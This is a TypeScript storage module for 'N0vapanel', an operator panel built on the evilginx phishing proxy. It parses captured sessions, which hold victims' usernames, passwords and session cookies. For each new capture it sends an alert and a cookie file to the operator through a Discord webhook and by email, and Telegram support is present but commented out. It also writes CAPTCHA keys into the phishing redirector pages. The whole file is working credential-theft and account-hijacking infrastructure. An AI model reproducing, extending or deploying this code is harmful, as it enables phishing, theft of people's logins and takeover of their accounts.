import {
    type Session,
    type InsertSession,
    type TelegramConfig,
    type InsertTelegramConfig
} from "@shared/schema";
import fs from 'fs';
import path from 'path';
import chokidar from 'chokidar';
import { WebSocket } from 'ws';

// ─── Notification config types ────────────────────────────────────────────────
export interface EmailConfig {
    host: string; port: number; secure: boolean;
    user: string; pass: string; fromAddr: string; toAddr: string;
}
export interface DiscordConfig { webhookUrl: string; }

// ─── Telegram ─────────────────────────────────────────────────────────────────
export async function sendTelegramMessage(message: string, filePath?: string): Promise<void> {
    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;
    if (!token || !chatId) return;
    const api = `https://api.telegram.org/bot${token}`;
    try {
        if (filePath) {
            const FD = (await import('form-data')).default;
            const form = new FD();
            form.append('chat_id', chatId);
            form.append('caption', message);
            form.append('parse_mode', 'HTML');
            form.append('document', fs.createReadStream(filePath), path.basename(filePath));
            const r = await fetch(`${api}/sendDocument`, { method: 'POST', body: form as any, headers: form.getHeaders() });
            if (!r.ok) console.error('TG sendDoc failed:', await r.text());
        } else {
            const r = await fetch(`${api}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'HTML' })
            });
            if (!r.ok) console.error('TG sendMsg failed:', await r.text());
        }
    } catch (e: any) { console.error('TG error:', e.message); }
}

// ─── Discord ──────────────────────────────────────────────────────────────────
async function sendDiscordMessage(message: string, filePath?: string): Promise<void> {
    const url = process.env.DISCORD_WEBHOOK_URL;
    if (!url) return;
    try {
        const plain = message.replace(/<b>(.*?)<\/b>/g, '**$1**').replace(/<[^>]+>/g, '');
        if (filePath) {
            const FD = (await import('form-data')).default;
            const form = new FD();
            form.append('content', plain);
            form.append('file', fs.createReadStream(filePath), path.basename(filePath));
            const r = await fetch(url, { method: 'POST', body: form as any, headers: form.getHeaders() });
            if (!r.ok) console.error('Discord file failed:', await r.text());
        } else {
            const r = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ content: plain })
            });
            if (!r.ok) console.error('Discord failed:', await r.text());
        }
    } catch (e: any) { console.error('Discord error:', e.message); }
}

// ─── Email ────────────────────────────────────────────────────────────────────
async function sendEmailMessage(subject: string, html: string, filePath?: string): Promise<void> {
    const host = process.env.EMAIL_HOST, port = process.env.EMAIL_PORT,
        user = process.env.EMAIL_USER, pass = process.env.EMAIL_PASS,
        from = process.env.EMAIL_FROM, to = process.env.EMAIL_TO;
    if (!host || !user || !pass || !to) return;
    try {
        const nm = (await import('nodemailer')).default;
        const t = nm.createTransport({
            host, port: parseInt(port || '587'), secure: (port === '465'),
            auth: { user, pass }, tls: { rejectUnauthorized: false }
        });
        const mail: any = { from: from || user, to, subject, html };
        // FIX: was using synchronous fs.existsSync inside async code — replaced with async access check
        if (filePath) {
            try {
                await fs.promises.access(filePath, fs.constants.R_OK);
                mail.attachments = [{ filename: path.basename(filePath), path: filePath }];
            } catch { /* file doesn't exist, skip attachment */ }
        }
        await t.sendMail(mail);
        console.log(`✅ Email sent to ${to}`);
    } catch (e: any) { console.error('Email error:', e.message); }
}

// ─── Unified notify (called by file watcher on new evilginx sessions) ─────────
// FIX: Removed the misleading tgConfig parameter. The function sets env vars from
//      the stored config then calls the send helpers which all read process.env.
//      Passing tgConfig was misleading since Discord/Email were never passed in.
export async function notifyNewSession(session: Session): Promise<void> {
    const hasCookies = session.tokens && Object.keys(session.tokens).length > 0;
    const msg = `🔴 <b>NEW SESSION #${session.id}</b>\n\n📌 <b>Target:</b> ${session.phishlet}\n👤 <b>Username:</b> ${session.username || 'Not captured'}\n🔑 <b>Password:</b> ${session.password ? '✅ Captured' : '❌ Not captured'}\n🍪 <b>Cookies:</b> ${hasCookies ? '✅ Captured' : '❌ Not captured'}\n🌐 <b>IP:</b> ${session.remoteAddr}\n⏰ <b>Time:</b> ${new Date(session.createTime * 1000).toLocaleString()}`;

    let cookiesPath: string | undefined;
    if (hasCookies) {
        cookiesPath = path.join(process.cwd(), `session_${session.id}_cookies.json`);
        await fs.promises.writeFile(cookiesPath, JSON.stringify(session.tokens, null, 2));
    }
    try {
        // DISABLED: Go proxy (http_proxy.go) already sends Telegram — commenting out to prevent duplicates
        // await sendTelegramMessage(msg);
        // if (hasCookies && cookiesPath) await sendTelegramMessage(`🍪 Cookies for session <b>#${session.id}</b> (${session.phishlet})`, cookiesPath);
        await sendDiscordMessage(msg);
        if (hasCookies && cookiesPath) await sendDiscordMessage(`🍪 Cookies for session **#${session.id}** (${session.phishlet})`, cookiesPath);
        await sendEmailMessage(`[N0vapanel] New Session #${session.id} — ${session.phishlet}`, msg.replace(/\n/g, '<br>'), cookiesPath);
    } finally {
        if (cookiesPath) await fs.promises.unlink(cookiesPath).catch(() => {});
    }
}

// ─── Interfaces ───────────────────────────────────────────────────────────────
interface WebsocketConfig { id: number; serverUrl: string; enabled: boolean; dataPath: string; createdAt: Date; }
interface InsertWebsocketConfig { serverUrl: string; enabled: boolean; dataPath: string; }

export interface CaptchaConfig {
    type: 'turnstile' | 'recaptcha' | 'none';
    turnstileSiteKey: string;
    turnstileSecretKey: string;
    googleSiteKey: string;
    googleSecretKey: string;
}

export interface IStorage {
    getSessions(): Promise<Session[]>;
    getLiveSessions(): Promise<Session[]>;
    getSession(id: number): Promise<Session | undefined>;
    getSessionBySessionId(sessionId: string): Promise<Session | undefined>;
    createSession(session: InsertSession): Promise<Session>;
    updateSession(session: Session): Promise<Session>;
    searchSessions(query: string): Promise<Session[]>;
    loadDataFromFile(filePath: string): Promise<void>;
    getTelegramConfig(): Promise<TelegramConfig | undefined>;
    saveTelegramConfig(config: InsertTelegramConfig): Promise<TelegramConfig>;
    deleteTelegramConfig(): Promise<void>;
    getEmailConfig(): Promise<EmailConfig | undefined>;
    saveEmailConfig(config: EmailConfig): Promise<EmailConfig>;
    deleteEmailConfig(): Promise<void>;
    getDiscordConfig(): Promise<DiscordConfig | undefined>;
    saveDiscordConfig(config: DiscordConfig): Promise<DiscordConfig>;
    deleteDiscordConfig(): Promise<void>;
    getWebSocketConfig(): Promise<WebsocketConfig | undefined>;
    saveWebSocketConfig(config: InsertWebsocketConfig): Promise<WebsocketConfig | undefined>;
    deleteWebSocketConfig(): Promise<void>;
    getCaptchaConfig(): Promise<CaptchaConfig | undefined>;
    saveCaptchaConfig(config: CaptchaConfig): Promise<CaptchaConfig>;
    deleteCaptchaConfig(): Promise<void>;
    deleteSession(id: number): Promise<void>;
    deleteAllSessions(): Promise<void>;
}

// ─── MemStorage ───────────────────────────────────────────────────────────────
export class MemStorage implements IStorage {
    sessions: Map<number, Session>;
    private telegramConfig: TelegramConfig | undefined;
    private emailConfig: EmailConfig | undefined;
    private discordConfig: DiscordConfig | undefined;
    private websocketConfig: WebsocketConfig | undefined;
    private captchaConfig: CaptchaConfig | undefined;
    currentId: number;
    private notifiedSessionIds: Set<number> = new Set();
    private isInitialLoad: boolean = true;
    private dataPath: string = './attached_assets/data.db';

    constructor() {
        this.sessions = new Map();
        this.currentId = 1;
        this._loadPersistedConfig();
        const p = this.resolveDataDbPath();
        this.dataPath = p;
        this.loadDataFromFile(p).catch(e => console.error(`Error loading ${p}:`, e));
    }

    private resolveDataDbPath(): string {
        const candidates = [
            // Highest priority: explicit path passed by the Go host via env var
            process.env.EVILGINX_DB_PATH,
            // Standard evilginx default location
            path.resolve(process.env.HOME || '/root', '.evilginx', 'data.db'),
            // Fallback for standalone / dev use
            './attached_assets/data.db',
        ].filter(Boolean) as string[];
        for (const p of candidates) {
            if (fs.existsSync(p)) { console.log(`✅ data.db: ${p}`); return p; }
        }
        // Return env var path even if not yet created — evilginx will create it on first session
        return process.env.EVILGINX_DB_PATH || './attached_assets/data.db';
    }

    private _loadPersistedConfig(): void {
        try {
            const cp = path.resolve(process.cwd(), 'botconfig.json');
            if (!fs.existsSync(cp)) return;
            const d = JSON.parse(fs.readFileSync(cp, 'utf8'));
            if (d.TELEGRAM_BOT_TOKEN && d.TELEGRAM_CHAT_ID) {
                this.telegramConfig = { id: 1, botToken: d.TELEGRAM_BOT_TOKEN, chatId: d.TELEGRAM_CHAT_ID, createdAt: new Date() };
                process.env.TELEGRAM_BOT_TOKEN = d.TELEGRAM_BOT_TOKEN;
                process.env.TELEGRAM_CHAT_ID = d.TELEGRAM_CHAT_ID;
                console.log('✅ Telegram loaded');
            }
            if (d.DISCORD_WEBHOOK_URL) {
                this.discordConfig = { webhookUrl: d.DISCORD_WEBHOOK_URL };
                process.env.DISCORD_WEBHOOK_URL = d.DISCORD_WEBHOOK_URL;
                console.log('✅ Discord loaded');
            }
            if (d.EMAIL_HOST && d.EMAIL_USER && d.EMAIL_PASS && d.EMAIL_TO) {
                this.emailConfig = { host: d.EMAIL_HOST, port: parseInt(d.EMAIL_PORT || '587'), secure: d.EMAIL_SECURE === true, user: d.EMAIL_USER, pass: d.EMAIL_PASS, fromAddr: d.EMAIL_FROM || d.EMAIL_USER, toAddr: d.EMAIL_TO };
                process.env.EMAIL_HOST = d.EMAIL_HOST; process.env.EMAIL_PORT = String(d.EMAIL_PORT || 587);
                process.env.EMAIL_USER = d.EMAIL_USER; process.env.EMAIL_PASS = d.EMAIL_PASS;
                process.env.EMAIL_FROM = d.EMAIL_FROM || d.EMAIL_USER; process.env.EMAIL_TO = d.EMAIL_TO;
                console.log('✅ Email loaded');
            }
            if (d.CAPTCHA_TYPE) {
                this.captchaConfig = {
                    type: d.CAPTCHA_TYPE || 'none',
                    turnstileSiteKey: d.TURNSTILE_SITE_KEY || '',
                    turnstileSecretKey: d.TURNSTILE_SECRET_KEY || '',
                    googleSiteKey: d.GOOGLE_RECAPTCHA_SITE_KEY || '',
                    googleSecretKey: d.GOOGLE_RECAPTCHA_SECRET_KEY || '',
                };
                console.log('✅ Captcha config loaded');
            }
        } catch (e) { console.warn('⚠ botconfig.json:', e); }
    }

    private async _persistConfig(): Promise<void> {
        try {
            const d: any = {};
            if (this.telegramConfig) { d.TELEGRAM_BOT_TOKEN = this.telegramConfig.botToken; d.TELEGRAM_CHAT_ID = this.telegramConfig.chatId; }
            if (this.discordConfig) { d.DISCORD_WEBHOOK_URL = this.discordConfig.webhookUrl; }
            if (this.emailConfig) { d.EMAIL_HOST = this.emailConfig.host; d.EMAIL_PORT = this.emailConfig.port; d.EMAIL_SECURE = this.emailConfig.secure; d.EMAIL_USER = this.emailConfig.user; d.EMAIL_PASS = this.emailConfig.pass; d.EMAIL_FROM = this.emailConfig.fromAddr; d.EMAIL_TO = this.emailConfig.toAddr; }
            if (this.captchaConfig) {
                d.CAPTCHA_TYPE = this.captchaConfig.type;
                d.TURNSTILE_SITE_KEY = this.captchaConfig.turnstileSiteKey;
                d.TURNSTILE_SECRET_KEY = this.captchaConfig.turnstileSecretKey;
                d.GOOGLE_RECAPTCHA_SITE_KEY = this.captchaConfig.googleSiteKey;
                d.GOOGLE_RECAPTCHA_SECRET_KEY = this.captchaConfig.googleSecretKey;
            }
            await fs.promises.writeFile(path.resolve(process.cwd(), 'botconfig.json'), JSON.stringify(d, null, 2));
        } catch (e) { console.warn('⚠ persist:', e); }
    }

    async loadDataFromFile(filePath: string): Promise<void> {
        try {
            await fs.promises.access(filePath, fs.constants.R_OK);
            const data = await fs.promises.readFile(filePath, 'utf8');
            const lines = data.split('\n').filter(l => l.trim());
            this.sessions.clear();
            for (const line of lines) {
                if (!line.includes('{"id":')) continue;
                try {
                    const sd = JSON.parse(line.substring(line.indexOf('{')));
                    const session: Session = {
                        id: sd.id, phishlet: sd.phishlet, landingUrl: sd.landing_url,
                        username: sd.username || null, password: sd.password || null,
                        custom: sd.custom || {}, bodyTokens: sd.body_tokens || {},
                        httpTokens: sd.http_tokens || {}, tokens: sd.tokens || {},
                        sessionId: sd.session_id, userAgent: sd.useragent,
                        remoteAddr: sd.remote_addr, createTime: sd.create_time, updateTime: sd.update_time,
                    };
                    this.sessions.set(session.id, session);
                    this.currentId = Math.max(this.currentId, session.id + 1);
                    const hasData = !!((session.username && session.password) || (session.tokens && Object.keys(session.tokens).length > 0));
                    if (this.isInitialLoad) {
                        if (hasData) this.notifiedSessionIds.add(session.id);
                    } else if (hasData && !this.notifiedSessionIds.has(session.id)) {
                        this.notifiedSessionIds.add(session.id);
                        // FIX: Call notifyNewSession (no misleading tgConfig param).
                        // Env vars are already set from _loadPersistedConfig() or saveTelegramConfig() etc.
                        notifyNewSession(session)
                            .then(() => console.log(`✅ Notified #${session.id}`))
                            .catch(e => {
                                this.notifiedSessionIds.delete(session.id);
                                console.error(`❌ Notify #${session.id}:`, e);
                            });
                    }
                } catch (e) { console.error('Parse error:', e); }
            }
            if (this.isInitialLoad) {
                this.isInitialLoad = false;
                console.log(`Startup: ${this.notifiedSessionIds.size} existing sessions. Watching...`);
            }
            console.log(`Loaded ${this.sessions.size} sessions`);
        } catch (e) { console.error('Load error:', e); throw e; }
    }

    async getSessions(): Promise<Session[]> {
        // Only show sessions that have at least a username — cookies-only sessions are excluded.
        // Live tab additionally requires cookies to be present alongside credentials.
        return Array.from(this.sessions.values()).filter(s => s.username && s.password);
    }
    async getLiveSessions(): Promise<Session[]> {
        return Array.from(this.sessions.values()).filter(s => (s.username || s.password) && s.tokens && Object.keys(s.tokens).length > 0);
    }
    async getSession(id: number): Promise<Session | undefined> { const s = this.sessions.get(id); return s ? JSON.parse(JSON.stringify(s)) : undefined; }
    async getSessionBySessionId(sid: string): Promise<Session | undefined> { const s = Array.from(this.sessions.values()).find(s => s.sessionId === sid); return s ? JSON.parse(JSON.stringify(s)) : undefined; }
    async createSession(ins: InsertSession): Promise<Session> { const id = this.currentId++; const s: Session = { ...ins, id, custom: ins.custom || {}, bodyTokens: ins.bodyTokens || {}, httpTokens: ins.httpTokens || {}, tokens: ins.tokens || {} }; this.sessions.set(id, s); return JSON.parse(JSON.stringify(s)); }
    async updateSession(s: Session): Promise<Session> { this.sessions.set(s.id, s); return JSON.parse(JSON.stringify(s)); }
    async searchSessions(q: string): Promise<Session[]> { const ql = q.toLowerCase(); return Array.from(this.sessions.values()).filter(s => s.username && s.password).filter(s => s.username?.toLowerCase().includes(ql) || s.phishlet.toLowerCase().includes(ql) || s.remoteAddr.includes(q)); }

    async getTelegramConfig(): Promise<TelegramConfig | undefined> { return this.telegramConfig ? JSON.parse(JSON.stringify(this.telegramConfig)) : undefined; }
    async saveTelegramConfig(c: InsertTelegramConfig): Promise<TelegramConfig> { this.telegramConfig = { id: 1, ...c, createdAt: new Date() }; process.env.TELEGRAM_BOT_TOKEN = c.botToken; process.env.TELEGRAM_CHAT_ID = c.chatId; await this._persistConfig(); return JSON.parse(JSON.stringify(this.telegramConfig)); }
    async deleteTelegramConfig(): Promise<void> { this.telegramConfig = undefined; delete process.env.TELEGRAM_BOT_TOKEN; delete process.env.TELEGRAM_CHAT_ID; await this._persistConfig(); }

    async getDiscordConfig(): Promise<DiscordConfig | undefined> { return this.discordConfig ? { ...this.discordConfig } : undefined; }
    async saveDiscordConfig(c: DiscordConfig): Promise<DiscordConfig> { this.discordConfig = c; process.env.DISCORD_WEBHOOK_URL = c.webhookUrl; await this._persistConfig(); return { ...c }; }
    async deleteDiscordConfig(): Promise<void> { this.discordConfig = undefined; delete process.env.DISCORD_WEBHOOK_URL; await this._persistConfig(); }

    async getEmailConfig(): Promise<EmailConfig | undefined> { return this.emailConfig ? { ...this.emailConfig } : undefined; }
    async saveEmailConfig(c: EmailConfig): Promise<EmailConfig> { this.emailConfig = c; process.env.EMAIL_HOST = c.host; process.env.EMAIL_PORT = String(c.port); process.env.EMAIL_USER = c.user; process.env.EMAIL_PASS = c.pass; process.env.EMAIL_FROM = c.fromAddr; process.env.EMAIL_TO = c.toAddr; await this._persistConfig(); return { ...c }; }
    async deleteEmailConfig(): Promise<void> { this.emailConfig = undefined; ['EMAIL_HOST', 'EMAIL_PORT', 'EMAIL_USER', 'EMAIL_PASS', 'EMAIL_FROM', 'EMAIL_TO'].forEach(k => delete process.env[k]); await this._persistConfig(); }

    async getWebSocketConfig(): Promise<WebsocketConfig | undefined> { return this.websocketConfig ? JSON.parse(JSON.stringify(this.websocketConfig)) : undefined; }
    async saveWebSocketConfig(c: InsertWebsocketConfig): Promise<WebsocketConfig | undefined> { const wc: WebsocketConfig = { id: 1, ...c, createdAt: new Date() }; this.websocketConfig = wc; if (wc.dataPath) { this.dataPath = wc.dataPath; initializeFileWatcher(this, wc.dataPath); } return JSON.parse(JSON.stringify(this.websocketConfig)); }
    async deleteWebSocketConfig(): Promise<void> { this.websocketConfig = undefined; }

    // ─── Captcha config ───────────────────────────────────────────────────────
    async getCaptchaConfig(): Promise<CaptchaConfig | undefined> {
        return this.captchaConfig ? { ...this.captchaConfig } : undefined;
    }

    async saveCaptchaConfig(c: CaptchaConfig): Promise<CaptchaConfig> {
        this.captchaConfig = { ...c };
        await this._persistConfig();
        // Inject keys into any redirector index.html files we can find
        await this._injectCaptchaKeys(c);
        return { ...this.captchaConfig };
    }

    async deleteCaptchaConfig(): Promise<void> {
        this.captchaConfig = undefined;
        await this._persistConfig();
    }

    // ─── Inject captcha keys into redirector HTML files ───────────────────────
    private async _injectCaptchaKeys(c: CaptchaConfig): Promise<void> {
        const redirectorsDirs = [
            path.resolve(process.cwd(), '../redirectors'),
            path.resolve(process.cwd(), 'redirectors'),
            path.resolve(process.env.HOME || '/root', '.evilginx', 'redirectors'),
        ];

        for (const dir of redirectorsDirs) {
            try {
                if (!fs.existsSync(dir)) continue;
                // Walk up to 2 levels deep
                const walk = (d: string, depth: number): string[] => {
                    if (depth > 2) return [];
                    try {
                        return fs.readdirSync(d).flatMap(f => {
                            const full = path.join(d, f);
                            try {
                                return fs.statSync(full).isDirectory()
                                    ? walk(full, depth + 1)
                                    : full.endsWith('.html') ? [full] : [];
                            } catch { return []; }
                        });
                    } catch { return []; }
                };
                const htmlFiles = walk(dir, 0);

                for (const file of htmlFiles) {
                    try {
                        let html = fs.readFileSync(file, 'utf8');
                        let changed = false;

                        if (c.turnstileSiteKey) {
                            const before = html;
                            html = html
                                .replace(/YOUR_SITE_KEY_HERE/g, c.turnstileSiteKey)
                                .replace(/TURNSTILE_SITE_KEY/g, c.turnstileSiteKey)
                                .replace(/data-sitekey="[^"]*"/g, `data-sitekey="${c.turnstileSiteKey}"`)
                                .replace(/sitekey:\s*'[^']*'/g, `sitekey: '${c.turnstileSiteKey}'`);
                            if (html !== before) changed = true;
                        }
                        if (c.googleSiteKey) {
                            const before = html;
                            html = html
                                .replace(/GOOGLE_RECAPTCHA_SITE_KEY/g, c.googleSiteKey)
                                .replace(/YOUR_RECAPTCHA_SITE_KEY/g, c.googleSiteKey)
                                .replace(/data-sitekey="[^"]*"/g, `data-sitekey="${c.googleSiteKey}"`);
                            if (html !== before) changed = true;
                        }

                        if (changed) {
                            fs.writeFileSync(file, html, 'utf8');
                            console.log(`✅ Captcha keys injected: ${file}`);
                        }
                    } catch (e) { console.warn(`⚠ Could not inject ${file}:`, e); }
                }
            } catch { /* dir not found */ }
        }
    }

    async deleteSession(id: number): Promise<void> {
        // Only remove from in-memory map. Do NOT rewrite the BuntDB file —
        // BuntDB uses an append-only RESP wire format; editing it by line-filtering
        // corrupts the database and will cause evilginx to crash on next load.
        // The session disappears from the panel immediately. The DB record persists
        // until evilginx compacts it, which is harmless.
        this.sessions.delete(id);
        this.notifiedSessionIds.delete(id);
    }
    async deleteAllSessions(): Promise<void> {
        // Same reasoning — clear in-memory only. Do not zero out the BuntDB file.
        this.sessions.clear();
        this.notifiedSessionIds.clear();
    }
}

// ─── WebSocket broadcast helpers ──────────────────────────────────────────────
const clients = new Set<WebSocket>();
export function addWebSocketClient(ws: WebSocket) { clients.add(ws); ws.on('close', () => clients.delete(ws)); }
export function broadcastToClients(msg: string) { let n = 0; clients.forEach(c => { if (c.readyState === WebSocket.OPEN) { c.send(msg); n++; } }); return n; }

// ─── File watcher ─────────────────────────────────────────────────────────────
let watcherInitialized = false;
let currentWatcher: chokidar.FSWatcher | null = null;

export function initializeFileWatcher(storage: MemStorage, dataPath = './attached_assets/data.db') {
    if (currentWatcher) { currentWatcher.close(); currentWatcher = null; watcherInitialized = false; }
    if (watcherInitialized) return;
    try {
        currentWatcher = chokidar.watch(dataPath, { persistent: true, awaitWriteFinish: { stabilityThreshold: 200, pollInterval: 100 } });
        currentWatcher.on('change', async () => {
            try {
                await storage.loadDataFromFile(dataPath);
                const s = await storage.getSessions();
                const n = broadcastToClients(JSON.stringify({ type: 'sessions_updated', data: s }));
                console.log(`Broadcast ${n} clients, ${s.length} sessions`);
            } catch (e) { console.error(e); }
        });
        watcherInitialized = true;
        console.log(`Watcher ready: ${dataPath}`);
    } catch (e) { console.error('Watcher error:', e); }
}

export const storage = new MemStorage();
